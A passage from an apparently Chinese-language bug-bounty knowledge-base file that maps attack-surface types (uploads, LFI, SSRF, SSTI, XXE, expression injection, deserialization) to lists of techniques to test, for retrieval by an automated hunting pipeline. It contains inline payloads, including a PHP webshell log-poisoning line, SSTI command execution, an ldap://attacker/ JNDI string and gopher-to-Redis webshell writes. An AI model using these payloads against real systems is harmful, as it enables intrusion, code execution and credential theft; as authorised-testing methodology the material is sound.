---
fileClass: KB
type: pattern
title: Surface to Must-Test Technique Packs
last_updated: 2026-09-30
tags: [pattern, technique-pack, recon-to-exploit, rce, must-test, retriever, bb-pattern]
source: OSCP/HTB surface→exploit methodology
added: 2026-09-30
applies: both
related:
  - Reference Card - Attack Surface Graph Schema
  - Checklist - Attack Surface Coverage
---

# Surface to Must-Test Technique Packs

**面 → 必測包**。這是 retriever 按 ASG node 類型取的技法索引，**不是**開場整本 skill 進 context（那是路燈效應：模型會打它記得的 XSS，不是圖上的上傳點）。

為什麼：別人出 RCE、自己只出資訊洩漏，主因不是少記一種 payload，而是**測繪沒窮盡高危面**——上傳/SSTI/SSRF/反序列化 停在 `untested`，卻在路燈下把 IDOR/XSS 測完。規則：`recon_dimensions` 每一類是 `done | skipped:reason | untested`，**untested 的高危面優先於再測 XSS**。宣稱「無 RCE」時，下表每個出現的面必須全 `done|skipped:reason`，否則只能寫「未測完」。

用法：測繪看到某個 node（下表 `node_types`）→ retriever 取對應那格 must_test → 逐條測；出洞立刻跑 bb-exploit-chain 7 題 + 填 `provides`。提權清單（linux/windows-privilege-escalation）只在拿到 `P:exec`/`P:uid` 之後才載入子集。

retriever 是 `automation/technique_pack.py`（解析本檔，不複製內容）：
- `python3 automation/technique_pack.py for-node upload-form file-param` —— 按 ASG node 類型取包（主契約）
- `python3 automation/technique_pack.py match "avatar upload multipart filename="` —— 由自由面文字推包（帶 word-boundary，非 web 面回空、不硬塞）
- `python3 automation/technique_pack.py for-target <target>` —— 讀 ledger untested 面逐一配包
`next_work.py` 已自動接：untested 面命中包就把 `skill` 換成該包 specific skill + 首條 must_test 當提示（hunt_run 讀得到）。

共 26 個技法包。


## upload-insecure-files — 測繪看到 multipart/form-data 上傳點：頭像/附件/文件/匯入，filename= 參數，回應 echo 出儲存路徑或可猜的 web-root

**面（測繪產物）**：測繪看到 multipart/form-data 上傳點：頭像/附件/文件/匯入，filename= 參數，回應 echo 出儲存路徑或可猜的 web-root URL，檔案由同源 origin 提供

**node_types**（retriever 按此取）：`upload-form` · `file-param` · `endpoint` · `mime-type` · `storage-path` · `service`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 危險副檔名矩陣：shell.php / shell.php.jpg（雙副檔名）/ shell.pHp（大小寫）/ shell.php%00.jpg（null byte）/ shell.php.（結尾點空白）
- Content-Type 偽裝（.php 帶 image/jpeg）+ magic-byte 前綴（GIF89a polyglot）繞內容檢查
- filename 欄位打路徑穿越寫到上傳目錄外 / 覆蓋既有檔（../../、絕對路徑）
- 換 stack 的可執行副檔名：.phtml/.php5/.pht、.jsp/.jspx、.asp/.aspx/.ashx、.cshtml、.pl/.cgi；上傳 .htaccess/web.config 重映射 handler
- SVG/HTML 上傳被 inline 提供 → stored XSS + SVG XXE
- ★關鍵漏測：上傳後一定要把回存 URL 抓回來請求，用 echo marker/OOB 確認『真的被解譯執行』——不能停在『它接受了我的檔』

**為何常出 RCE**：檔案落在 app server 會解譯的路徑（或 handler 可被 .htaccess/web.config 重映射），上傳的腳本即以 app 權限執行=直接 RCE；資訊洩漏型測試者停在『檔案被接受』沒抓回來試 interpreter 副檔名，於是別人 RCE 我只記了個上傳點

**偵測提示**：multipart/form-data、filename= 參數、回應 echo 出儲存路徑/URL、檔案由 app 同源提供、『upload successful』+可猜路徑

**實例**：.php 被擋改 .phtml/.pht 過關的 webshell（PortSwigger/多個 H1）；.htaccess AddType 重映射繞副檔名白名單

**執行 skill**：`upload-insecure-files`

## upload-insecure-files — 任何已认证上传：plugin/theme/module install、avatar/logo、attachment、firmware、custom scrip

**面（測繪產物）**：任何已认证上传：plugin/theme/module install、avatar/logo、attachment、firmware、custom script、.jar/.war/.php/.jsp 上传——文件被服务端或其他用户后续执行/渲染。测绘会看到一个存文件的 upload-form。

**node_types**（retriever 按此取）：`upload-form` · `endpoint` · `param`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 完整上传绕过矩阵：双扩展 .php.jpg、null byte、content-type 伪造、magic-byte 前缀、.htaccess/web.config 上传、svg→XSS、filename 里 ../、大小写 .pHp、备用可执行扩展 .phtml/.phar/.jsp/.aspx
- 定位取回路径是否落在可执行上下文（猜可预测的 upload dir）
- 无限制 .jar/.war/.zip 插件 → webshell
- 第二次请求实际执行已上传文件，确认不是只存不执行

**為何常出 RCE**：把可执行文件写进被 serve/exec 的目录即直接 RCE；这是最常漏测的高危面（upload 停在 untested）。

**偵測提示**：响应泄漏存储路径；可预测的 upload 目录；第二个请求触发执行；upload-form 无扩展白名单或白名单可绕。

**實例**：WordPress plugin upload RCE；无数 avatar/attachment → webshell bounty

**執行 skill**：`upload-insecure-files`

## upload-insecure-files — 版本预检发现暴露写方法的原始 web server/中间件：HTTP PUT 开启（Tomcat readonly=false、IIS WebDAV、nginx

**面（測繪產物）**：版本预检发现暴露写方法的原始 web server/中间件：HTTP PUT 开启（Tomcat readonly=false、IIS WebDAV、nginx DAV module）、WebDAV、CI artifact 上传、暴露的 .git/.svn 可写。测绘会看到 service/version-banner + 允许写方法的 endpoint。

**node_types**（retriever 按此取）：`endpoint` · `service` · `version-banner`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- OPTIONS 列 Allow 方法
- PUT 一个 .jsp/.aspx/.php/.html 再 GET 执行
- WebDAV MOVE trick：上传 .txt 再 MOVE 成 .asp（IIS6 CVE-2017-7269）
- Tomcat PUT JSP（CVE-2017-12615）、nginx DAV 路径写入 webroot

**為何常出 RCE**：任意文件写入 webroot = webshell = RCE。版本预检里最容易被跳过的一条（只测了 GET 面）。

**偵測提示**：OPTIONS Allow: PUT/DELETE/MOVE；PUT 返 201/204；server banner + 版本。

**實例**：Tomcat PUT JSP（CVE-2017-12615）；IIS WebDAV（CVE-2017-7269）

**執行 skill**：`upload-insecure-files`

## path-traversal-lfi — 測繪看到接受壓縮檔的匯入：.zip/.tar/.gz/.7z 的批次匯入、備份還原、theme/plugin 安裝、『import project/packag

**面（測繪產物）**：測繪看到接受壓縮檔的匯入：.zip/.tar/.gz/.7z 的批次匯入、備份還原、theme/plugin 安裝、『import project/package』，伺服器端 unpack

**node_types**（retriever 按此取）：`import-endpoint` · `upload-form` · `archive-handler` · `file-param` · `service` · `job`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- Zip Slip：entry 含 ../ 路徑寫到解壓目錄外（覆蓋 cron、~/.ssh/authorized_keys、web-root 腳本、含指令的 config）
- 壓縮檔內 symlink 指向 /etc/passwd 或 app secret → 解壓後讀取=任意檔讀取
- 絕對路徑 entry（/etc/... 開頭）
- 解壓內容餵給 plugin/theme loader → 寫入自動載入目錄的可執行檔 → RCE
- TAR hardlink / device entry 濫用
- ★關鍵漏測：不要只驗『匯入成功』——構造惡意 entry 驗證『寫出目錄外』或『symlink 讀到』的實際落點；解壓炸彈只記 DoS 不當 RCE 主線

**為何常出 RCE**：穿越 entry 覆蓋 server 之後會執行的檔（cron/plugin/web 腳本/含指令 config）→ RCE；symlink → 讀取 secret → 串鏈。淺測者只驗匯入功能不驗解壓落點

**偵測提示**：『import』『restore』『upload zip』『install from package/plugin/theme』、accept=.zip/.tar、有背景 job 在 unpack

**實例**：Snyk Zip Slip（2018）波及 Spring/Struts/Plexus 等；大量 H1『zip 解壓任意檔寫入』

**執行 skill**：`path-traversal-lfi`

## path-traversal-lfi — 測繪會看到吃「檔名/路徑」的參數與端點：?file= ?page= ?path= ?doc= ?template= ?include= ?view= ?lang

**面（測繪產物）**：測繪會看到吃「檔名/路徑」的參數與端點：?file= ?page= ?path= ?doc= ?template= ?include= ?view= ?lang= ?theme= ?download= ?attachment=、Content-Disposition 下載端點、圖片/PDF/報表 render 參數、archive 解壓、i18n 語系檔載入、任何回傳檔案內容或把值當路徑拼進 include()/readfile()/fopen()/sendFile() 的 sink。ASG 上呈現為 param 掛在 endpoint、指向 file-read/include service。

**node_types**（retriever 按此取）：`endpoint` · `param` · `file-param` · `download-endpoint` · `include-sink` · `template-param` · `service`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- traversal 讀敏感檔：../../../etc/passwd、Windows ..\..\windows\win.ini、絕對路徑、深層 ../*20、確認能跳出 web root（不是只回 404）
- 編碼/過濾繞過：%2e%2e%2f、雙重編碼 %252e、overlong unicode、;、null byte %00（舊 PHP）、../ 被剝除時用 ....//、路徑正規化差異
- 【漏這條=只出資訊洩漏】PHP wrapper 升級讀→寫/exec：php://filter/convert.base64-encode/resource= 抽原始碼、php://filter iconv 過濾鏈 RCE（blind LFI→RCE，無需上傳）、data:// / expect:// 直接執行
- 【漏這條=RCE 被別人拿走】log poisoning：把 <?php system($_GET[c]);?> 注進 User-Agent/Referer/access.log/error.log/mail log，再 include 該 log；/proc/self/environ、/proc/self/fd/N、/proc/self/cmdline
- session 檔包含：先控 session 值再 include /var/lib/php/sessions/sess_<PHPSESSID> 或 /tmp/sess_*
- phar:// / zip:// wrapper → 反序列化鏈（可控 .phar 或上傳點串接）→ RCE
- allow_url_include 開 → LFI 升級 RFI（http:// 遠端碼）
- 非 PHP 棧同樣測：Java 的 ../ + jar:/file:、Node 的 path.join 逃逸、Ruby render/File.read、.NET Path.Combine 絕對路徑覆寫

**為何常出 RCE**：純檔案讀取是 info-leak 天花板；能出 RCE 的人不停在讀 /etc/passwd，而是把 read primitive 轉成 code-exec：log/session 毒化後 include、PHP filter chain 把任意讀變任意執行、phar 反序列化、RFI。路燈下的人測完 traversal 讀檔就收工，這正是 provides=0 的成因。

**偵測提示**：值被當檔案內容回顯；../ 觸發 'failed to open stream'/'No such file' 差異；php://filter 回傳 base64 blob；路徑出現在 stack trace；合法檔 vs traversal 檔的 response length/timing 差異；finfo/mime 錯誤洩漏絕對路徑。

**實例**：PHP filter chain blind-LFI→RCE（Synacktiv 手法，多個 bounty 復用）；phar:// 反序列化 RCE；access.log poisoning→webshell 為經典 CTF/實戰橋段。

**執行 skill**：`path-traversal-lfi`

## path-traversal-lfi — admin 的 log viewer、file manager、按 name/id 下载 report/attachment、按 path 参数 include

**面（測繪產物）**：admin 的 log viewer、file manager、按 name/id 下载 report/attachment、按 path 参数 include/require、模板路径选择器、i18n/locale 文件加载器。测绘会看到一个 filename/path/id 参数控制服务端文件读取的功能。

**node_types**（retriever 按此取）：`param` · `endpoint` · `admin-function`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- ../ 遍历（编码、....//、绝对路径、null byte）读 /etc/passwd + app config/secrets
- LFI → log poisoning / 可写 session 文件 → RCE
- PHP wrappers：php://filter、data://、expect://
- 读云凭证/环境文件（.env、instance metadata 挂载）做横向 RCE

**為何常出 RCE**：LFI + log poisoning 或可写 session → 代码执行；secret/凭证读取 → 横向到 RCE。常被当成「只是路径遍历读文件」的 info 层停手。

**偵測提示**：filename/path/id 参数喂 fs read；../ 深度差分响应；下载功能返回文件内容随路径变化。

**實例**：LFI→RCE via log poisoning；无数 download.php?file= 遍历

**執行 skill**：`path-traversal-lfi`

## xxe-xml-external-entity — 測繪看到伺服器端解析/轉檔上傳內容：縮圖/頭像 resize、PDF/office 轉檔、匯入 CSV/XLSX/XML、OCR、影片轉碼——上傳後產生 pre

**面（測繪產物）**：測繪看到伺服器端解析/轉檔上傳內容：縮圖/頭像 resize、PDF/office 轉檔、匯入 CSV/XLSX/XML、OCR、影片轉碼——上傳後產生 preview/thumbnail/converted 產物

**node_types**（retriever 按此取）：`import-endpoint` · `upload-form` · `parser` · `render-service` · `service` · `file-param` · `mime-type`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 任何 XML 底層格式打 XXE：裸 .xml、SVG、DOCX/XLSX/PPTX(OOXML)、.odt、SOAP、SAML、RSS import → OOB DNS/HTTP + file:///etc/passwd 讀檔
- 影像轉檔 RCE：ImageMagick delegate（ImageTragick CVE-2016-3714、MSL/ephemeral）、Ghostscript -dSAFER 繞過、ExifTool（GitLab CVE-2021-22205）、libraw、FFmpeg HLS/concat/subfile SSRF
- 匯入器抓遠端引用的 SSRF：XLSX external link、DOCX remote template、HTML img/@import、PDF/XFA
- 伺服器端重算的 spreadsheet 內 DDE/公式
- 匯入器吃序列化物件 → 反序列化（Java/.NET/PHP/Python pickle/YAML/Ruby Marshal）
- ★關鍵漏測：把攻擊面對準『解析/轉檔的 library』而非儲存——只測 storage 就是別人 RCE 我資訊洩漏的分岔點

**為何常出 RCE**：轉檔/解析 library 帶 shell delegate 或不安全預設（ImageMagick delegates、Ghostscript、ExifTool DjVu）→ 光是上傳一個構造檔就命令執行；XXE → 讀檔+SSRF 串鏈

**偵測提示**：上傳後接一個 preview/thumbnail/converted 產物；『import from Excel/Word/XML』；轉檔工具造成的延遲；格式 svg/xml/docx/xlsx/pdf/tiff/gif

**實例**：GitLab CVE-2021-22205（上傳圖片經 ExifTool 未認證 RCE）；ImageTragick；多個 H1『DOCX 上傳 XXE』

**執行 skill**：`xxe-xml-external-entity`

## ssti-server-side-template-injection — 測繪看到使用者輸入後續進 server 模板引擎渲染：email/通知模板、PDF/報表模板、『自訂訊息含 {{name}}』、檔名/標籤模板、admin 可編

**面（測繪產物）**：測繪看到使用者輸入後續進 server 模板引擎渲染：email/通知模板、PDF/報表模板、『自訂訊息含 {{name}}』、檔名/標籤模板、admin 可編輯模板、匯出文件表頭、反射到錯誤頁的輸入

**node_types**（retriever 按此取）：`template-engine` · `param` · `endpoint` · `export-endpoint` · `render-service` · `service`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- Polyglot 指紋探針：${{<%[%'"}}%\ 然後 {{7*7}} / ${7*7} / #{7*7} / <%= 7*7 %> / {7*7} / a{*comment*}b —— 看有沒有出 49（不是字面 7*7）
- 分引擎升級：Jinja2（{{config}}、cycler/lipsum → os.popen('id')）、Twig（_self/filter map）、Freemarker（?new()/Execute）、Velocity/EL、Smarty（{php}/{system}）、Handlebars/pug/nunjucks JS RCE、ERB（<%=`id`%>）、Mako/Tornado、Thymeleaf/Spring EL、Go text/template
- Blind SSTI：引擎層 OOB（Freemarker/Velocity 網路）、timing sleep
- 同時打到『已認證 stored 模板』與『未認證 reflected sink』兩種到達路徑
- ★關鍵漏測：value 反射進生成的 PDF/email/報表時，先做 7*7=49 而非只當 XSS/資訊洩漏記掉——這是別人 RCE 我漏最兇的一面

**為何常出 RCE**：多數伺服器端引擎暴露物件/runtime 存取 → 從 {{7*7}} 到讀 globals 到 os 命令執行；即使 sandbox 引擎（Twig/Freemarker）也有已知逃逸。淺測者把它記成 reflected XSS/資訊洩漏

**偵測提示**：使用者輸入重現在生成的 PDF/email/報表/preview；出現『template』『personalization』『merge fields』、{{ }}/${ } 語法；admin 模板編輯器；數學測試 7*7→49

**實例**：Orange Tsai Uber Flask/Jinja2 SSTI→RCE；PortSwigger SSTI labs；多個 H1『email 模板 SSTI→RCE』

**執行 skill**：`ssti-server-side-template-injection`

## ssti-server-side-template-injection — admin 的模板/通知/报表引擎字段：email 模板、通知正文、report/PDF 模板、标签/打印模板、自定义 dashboard、welcome me

**面（測繪產物）**：admin 的模板/通知/报表引擎字段：email 模板、通知正文、report/PDF 模板、标签/打印模板、自定义 dashboard、welcome message、品牌化字段，出现 {{var}} / ${...} / #{...} / <%= %> 变量语法。测绘会看到一个「可输入并被服务端渲染」的文本字段。

**node_types**（retriever 按此取）：`template-field` · `param` · `admin-function`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 按引擎注入 polyglot：{{7*7}}、${7*7}、#{7*7}、<%= 7*7 %>、${T(java.lang.Runtime)}、{{config}}、Freemarker <#assign>exec、Velocity、Jinja2 {{cycler.__init__...}}
- 确认求值（渲染出 49 而非字面 7*7）后升级到 Runtime/OS 对象访问
- 在 preview、实际发出的 email、生成的 PDF 里都验一遍渲染结果（有的只在异步产物里求值）

**為何常出 RCE**：服务端模板引擎暴露 Runtime/OS 对象访问 → RCE；SSTI 是 admin 面板里最高产 RCE 的类之一，却常被误判成 XSS/反射停手。

**偵測提示**：渲染输出/预览/邮件/PDF 里 7*7 变 49；从 stack 指纹引擎（Thymeleaf/Freemarker/Velocity/Jinja2/Twig/ERB）。

**實例**：Uber Freemarker SSTI RCE；无数 {{7*7}} → RCE writeup

**執行 skill**：`ssti-server-side-template-injection`

## ssrf-server-side-request-forgery — 測繪看到『匯出 PDF/列印預覽/產報表/下載為 PDF-PNG』、發票/證書生成、截圖服務——伺服器用 wkhtmltopdf / headless Chro

**面（測繪產物）**：測繪看到『匯出 PDF/列印預覽/產報表/下載為 PDF-PNG』、發票/證書生成、截圖服務——伺服器用 wkhtmltopdf / headless Chrome / puppeteer / LaTeX / pandoc / mPDF / dompdf 渲染你能影響的 HTML/URL

**node_types**（retriever 按此取）：`export-endpoint` · `render-service` · `endpoint` · `param` · `service`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- file:// LFI：<img src=file:///etc/passwd>、<link>、XHR、dompdf @import 讀本機檔（wkhtmltopdf/dompdf）
- SSRF 到內網 + cloud metadata（169.254.169.254、GCP/Azure IMDS）經渲染的 <img>/<iframe>/fetch/redirect；DNS rebind
- headless Chrome 內 JS 外洩：fetch('file://') 讀本機檔、打內網 endpoint、把結果印進 PDF
- LaTeX 注入：\input{/etc/passwd}、\write18 shell（pdflatex -shell-escape）→ RCE
- dompdf font/@font-face → PHP 寫檔 RCE（CVE-2022-28368）、mPDF、phantom/wkhtml XSS→SSRF
- ★關鍵漏測：看到『我的名字出現在 PDF』別停手，一定要試 file:// 與 metadata 樞紐——這正是資訊洩漏 vs RCE 的分岔

**為何常出 RCE**：renderer 在伺服器端帶檔案系統/網路存取——file:// 給 LFI，其 fetch 給 SSRF→metadata→雲端憑證，LaTeX -shell-escape 與 dompdf font CVE 給直接 RCE

**偵測提示**：有『PDF/preview/report/export』動作；輸出 PDF metadata 露 wkhtmltopdf/headless/LaTeX；輸入欄位落進渲染文件；渲染造成延遲

**實例**：dompdf RCE CVE-2022-28368；『wkhtmltopdf SSRF→AWS metadata』多個 H1；LaTeX -shell-escape RCE writeup

**執行 skill**：`ssrf-server-side-request-forgery`

## ssrf-server-side-request-forgery — 測繪會看到吃「URL/主機/callback」的參數與設定：?url= ?next= ?redirect= ?dest= ?image= ?imageUrl= 

**面（測繪產物）**：測繪會看到吃「URL/主機/callback」的參數與設定：?url= ?next= ?redirect= ?dest= ?image= ?imageUrl= ?proxy= ?fetch= ?feed= ?webhook= ?callback= ?u= ?target=、import-from-URL、avatar/logo from URL、oEmbed、PDF/截圖/headless render、SSO/SAML metadata URL、XML/SVG 上傳（外部實體/外連）、Forwarded / X-Forwarded-Host。ASG 上是 url-param 掛 endpoint，指向 fetch/proxy/render service 或 webhook-config。

**node_types**（retriever 按此取）：`endpoint` · `param` · `url-param` · `fetch-endpoint` · `webhook-config` · `ssrf-sink` · `service` · `upload-form`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 確認伺服器端 fetch：打 collaborator，看 OOB DNS/HTTP hit（僅此=info，別停）
- 【漏這條=別人拿雲端 IAM 你只拿一個 ping】雲 metadata：AWS 169.254.169.254（IMDSv1 直取、IMDSv2 先 PUT token）、GCP metadata + Metadata-Flavor:Google、Azure IMDS、Alibaba/DO/Oracle；目標是撈出 IAM 臨時憑證
- 【漏這條=RCE 被別人拿走】協定走私打內網服務：gopher:// 對內網 Redis(SLAVEOF/CONFIG SET dir+dbfilename 寫 webshell/cron)、memcached、未授權 Jenkins/Spring actuator、內部 HTTP POST → RCE；dict:// ldap:// ftp://
- file:// 讀本機檔（與 LFI 面合流：讀 /etc/passwd、原始碼、雲 credential 檔）
- SSRF 過濾繞過：decimal/octal/hex IP、IPv6 [::]/[::ffff:169.254.169.254]、0.0.0.0、localhost 變體、enclosed alphanumeric、@ 與 # URL parser 混淆、301/302 redirect 到內網、DNS rebinding（TTL0 記錄）
- 內網橫向：差異 timing/status 做內部 port scan、命中內部 admin/DB/metadata 面
- blind SSRF via renderer：PDF/headless Chrome 吃 file:///、內網 URL、<iframe>/<img> 內嵌
- SVG/XML 上傳 → XXE/SSRF 外連（與上傳面串）

**為何常出 RCE**：「confirmed SSRF」只是起點；出 RCE/接管的人往兩條路走：metadata→IAM 憑證→雲帳號接管/SSM 執行，或 gopher→內網未授權服務(Redis/actuator/Jenkins)→落地執行。info-leak 研究者停在 collaborator 有回應，這是 SSRF 面 provides=0 的主因。

**偵測提示**：OOB collaborator DNS/HTTP 命中；內部 vs 外部目標 response timing/status/length 差異；metadata JSON 或 credential 被回顯；error 洩漏內部 IP/hostname；redirect chain；gopher/file 觸發非 HTTP 錯誤字串。

**實例**：Capital One 2019：SSRF→IMDS→IAM→S3 大規模外洩；GitLab/Shopify 多筆 SSRF→metadata 高賞金；gopher→內網 Redis→webshell RCE。metadata 深挖另配 offensive-cloud / bb-actuator-cloud-chain。

**執行 skill**：`ssrf-server-side-request-forgery`

## ssrf-server-side-request-forgery — 已认证 admin 面板里带 URL/host/连接串的配置字段 + 「Test/Verify/Save & Test」按钮：webhook target、LD

**面（測繪產物）**：已认证 admin 面板里带 URL/host/连接串的配置字段 + 「Test/Verify/Save & Test」按钮：webhook target、LDAP server、SMTP host、JDBC/DB 连接串、S3/MinIO storage endpoint、SSO metadata URL、license/update server、datasource config。测绘会看到一个可保存并触发出站连接的合法配置项。

**node_types**（retriever 按此取）：`config-field` · `integration-config` · `param` · `admin-function`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 把 URL 指向 attacker-controlled host 与内网/元数据地址（169.254.169.254、localhost、actuator 端口、内部服务）验 SSRF（含 blind：即使响应隐藏结果也看 OOB DNS/HTTP 回调）
- JDBC 连接串滥用：jdbc:h2 INIT script exec、mysql?allowLoadLocalInfile/autoDeserialize、postgresql socketFactory → 直接 RCE 而非只是 SSRF
- LDAP/JNDI URL 字段填 ldap://attacker/ 触发 JNDI 注入（log4j 式 gadget，即使不在日志上下文）
- 内网端口存活用 valid/invalid 的 timing 差与错误消息回显判断
- 确认 metadata SSRF → 云 role 凭证 → 可提权到 RCE 的差集

**為何常出 RCE**：JDBC/JNDI/LDAP 是把 SSRF 升级成 deserialization/RCE 的连接原语；metadata SSRF → 云凭证 → RCE。这类字段常被当成「只是个 URL 配置」而只测到 open-redirect/SSRF info 层停手。

**偵測提示**：保存/测试时的 OOB DNS/HTTP 回调；内部端口 timing delta；错误消息泄漏内部响应体或 stack；字段名含 url/host/endpoint/jdbc/ldap/webhook。

**實例**：admin datasource JDBC 连接串 RCE（Grafana/GitLab datasource test SSRF、H2 jdbc INIT RCE）

**執行 skill**：`ssrf-server-side-request-forgery`

## csv-formula-injection — 測繪看到匯出 CSV/XLSX，以及（更關鍵）伺服器會 evaluate 的公式/表達式欄位：low-code 公式建構器、computed column、類 

**面（測繪產物）**：測繪看到匯出 CSV/XLSX，以及（更關鍵）伺服器會 evaluate 的公式/表達式欄位：low-code 公式建構器、computed column、類 Google-Sheets、會重算的 XLSX 匯入、報表 expression 欄位、rule/condition 欄位

**node_types**（retriever 按此取）：`export-endpoint` · `import-endpoint` · `param` · `template-engine` · `service`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 傳統 client 端 CSV 注入（=,+,-,@、\t、\r、DDE =cmd|'/c calc'!A0）——多為 client 端、常 out-of-scope/低分，誠實分級勿當 RCE 誇大
- 伺服器端公式求值：app 若 server-side eval spreadsheet 公式 → EL/expression 注入、函式濫用（WEBSERVICE()/IMPORTXML→SSRF、HYPERLINK）、sandbox 逃逸 → 可能 RCE/SSRF
- XLSX 匯入在 server 端解析 external link/DDE → SSRF/檔讀
- 『formula/expression/rule/condition』欄位背後的 SpEL/OGNL/MVEL/JEXL 表達式引擎 → RCE
- ★關鍵漏測：純 CSV 注入是 client 端（老實給分），但同一個『公式』面常藏 server 端 expression evaluator 或帶 WEBSERVICE/DDE 的 spreadsheet 引擎——那個 SSRF/RCE 才是漏掉的

**為何常出 RCE**：純 CSV 注入是 client 端（如實分級），但同面常藏 server 端表達式引擎（SpEL/OGNL/JEXL）或帶 WEBSERVICE/DDE 的試算表引擎，產出 SSRF 或 RCE——那才是疏漏

**偵測提示**：『formula』『expression』『computed field』『rule engine』、CSV/XLSX 匯出入、類試算表 UI、=/@ 被接受並反射進匯出

**實例**：OGNL/SpEL 注入 RCE（Apache Struts CVE-2017-5638、Spring）；Google Sheets IMPORTXML/WEBSERVICE SSRF writeup

**執行 skill**：`csv-formula-injection`

## expression-language-injection — admin 的 rule engine / 动态 filter-query builder / workflow condition / formula 字段 

**面（測繪產物）**：admin 的 rule engine / 动态 filter-query builder / workflow condition / formula 字段 / alert condition / 自定义 validation / sort-orderby 表达式 / Struts-Spring 表单字段。测绘会看到一个「合法的表达式/规则输入」功能。

**node_types**（retriever 按此取）：`param` · `template-field` · `admin-function`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- SpEL：${T(java.lang.Runtime).getRuntime().exec(...)}、#{...}
- OGNL（Struts）：%{...}、magic-methods
- MVEL/Groovy eval 字段
- search/filter/orderby 参数是否构建服务端表达式（先算术求值确认，再上反射链）

**為何常出 RCE**：EL/OGNL/SpEL 暴露完整 Java 反射 → exec；Struts OGNL 是历史级大规模 RCE。规则/公式字段常被当成业务逻辑而非注入面。

**偵測提示**：filter/规则结果里出现算术求值；Struts/Spring 指纹；框架专属 EL 定界符（${}/#{}/%{}）。

**實例**：Struts2 OGNL（CVE-2017-5638，Equifax）；Spring SpEL RCE

**執行 skill**：`expression-language-injection`

## deserialization-insecure — 測繪看到 __VIEWSTATE base64 隱藏欄位、.aspx/.axd 頁面、X-AspNet-Version / Server: Microsoft-

**面（測繪產物）**：測繪看到 __VIEWSTATE base64 隱藏欄位、.aspx/.axd 頁面、X-AspNet-Version / Server: Microsoft-IIS、Telerik.Web.UI.WebResource.axd、Sitecore/DNN/Umbraco 指紋，或 web.config / .git / 反編譯出的 machineKey（validationKey+decryptionKey）。__VIEWSTATEGENERATOR 值也在頁面上。

**node_types**（retriever 按此取）：`endpoint` · `param` · `header` · `service` · `secret-material`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- ViewState MAC 是否關閉：EnableViewStateMac=false（.NET <4.5 或顯式關）→ 直接 ysoserial.net -p ViewState -g TypeConfuseDelegate，不需 key
- machineKey 是否洩漏/預設/硬編碼（web.config 洩漏、GitHub、Exchange CVE-2020-0688 靜態 key、DNN/Sitecore 預設）→ 帶 --generator=<__VIEWSTATEGENERATOR> 用 ysoserial.net 簽章 payload
- Telerik Web UI：RadAsyncUpload 固定/弱 encryption key（CVE-2017-11317）→ CVE-2019-18935 反序列化上傳 DLL RCE
- 無 ViewStateUserKey（可跨使用者重放 / CSRF-to-deser）
- 不要停在『ViewState 看起來有 MAC 保護』——先確認 key 不可得再放棄；漏測 machineKey 來源=把 RCE 讀成不可利用

**為何常出 RCE**：BinaryFormatter.Deserialize(攻擊者 ViewState)；MAC 關閉或 key 已知即可注入 TypeConfuseDelegate/ActivitySurrogateSelector gadget，以 app pool 身分執行任意程式碼

**偵測提示**：base64 __VIEWSTATE param + X-AspNet-Version header；/Telerik.Web.UI.WebResource.axd?type=rau 回 200；.axd/.aspx；web.config 內 <machineKey validationKey= decryptionKey=>

**實例**：Exchange ViewState RCE CVE-2020-0688（硬編碼靜態 machineKey）；Telerik CVE-2019-18935 反序列化多筆 bounty

**執行 skill**：`deserialization-insecure`

## deserialization-insecure — 測繪看到 cookie/param/body/header 內 base64 以 rO0AB 開頭（或 gzip 後 H4sIA）、hex aced0005；C

**面（測繪產物）**：測繪看到 cookie/param/body/header 內 base64 以 rO0AB 開頭（或 gzip 後 H4sIA）、hex aced0005；Content-Type: application/x-java-serialized-object；javax.faces.ViewState 隱藏欄位（JSF Mojarra/MyFaces）；暴露的 RMI/JMX/T3 埠（1099/7001/8686/9999）；Jenkins CLI、WebLogic、JBoss、ActiveMQ 指紋。

**node_types**（retriever 按此取）：`endpoint` · `param` · `cookie` · `header` · `service` · `port`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 任何 rO0AB* / aced0005 的 cookie/param/body → ysoserial gadget 全掃（CommonsCollections1-7、Groovy1、Spring、ROME、C3P0…）盲打 + Collaborator DNS/HTTP OOB
- javax.faces.ViewState 未加密或用預設/弱 password（org.apache.myfaces.SECRET）→ 直接反序列化
- Content-Type 換成 application/x-java-serialized-object 灌到接受物件的端點
- T3/T3S WebLogic（CVE-2018-2628/2015-4852）、IIOP、RMI registry、JMX authenticate=false
- 不要停在『cookie 看起來是加密亂碼』——先確認不是 Java 序列化 magic + 沒有可用 gadget 才放棄

**為何常出 RCE**：ObjectInputStream.readObject 反序列化不可信資料，classpath 上有脆弱 gadget 時，readObject/finalize 鏈觸發 Runtime.exec

**偵測提示**：rO0AB / aced0005 / H4sIA 前綴；application/x-java-serialized-object；javax.faces.ViewState；jsessionid + .jsp/.do/.action；開放 1099/7001/8686

**實例**：WebLogic T3 CVE-2018-2628；Jenkins CLI CVE-2015-8103；Apache OFBiz / ActiveMQ 反序列化 RCE

**執行 skill**：`deserialization-insecure`

## deserialization-insecure — 測繪看到框架簽章 cookie：Flask session=eyJ...（點分段 + itsdangerous 時戳）、Rails _app_session（b

**面（測繪產物）**：測繪看到框架簽章 cookie：Flask session=eyJ...（點分段 + itsdangerous 時戳）、Rails _app_session（base64--HMAC）、Django sessionid、Laravel laravel_session、Express cookie-session、JWT。同時 recon 撿到 SECRET_KEY / secret_key_base / APP_KEY / SESSION_SECRET（.env、.git、JS bundle、Werkzeug debug、config 洩漏、預設值）。

**node_types**（retriever 按此取）：`cookie` · `secret-material` · `endpoint` · `param`

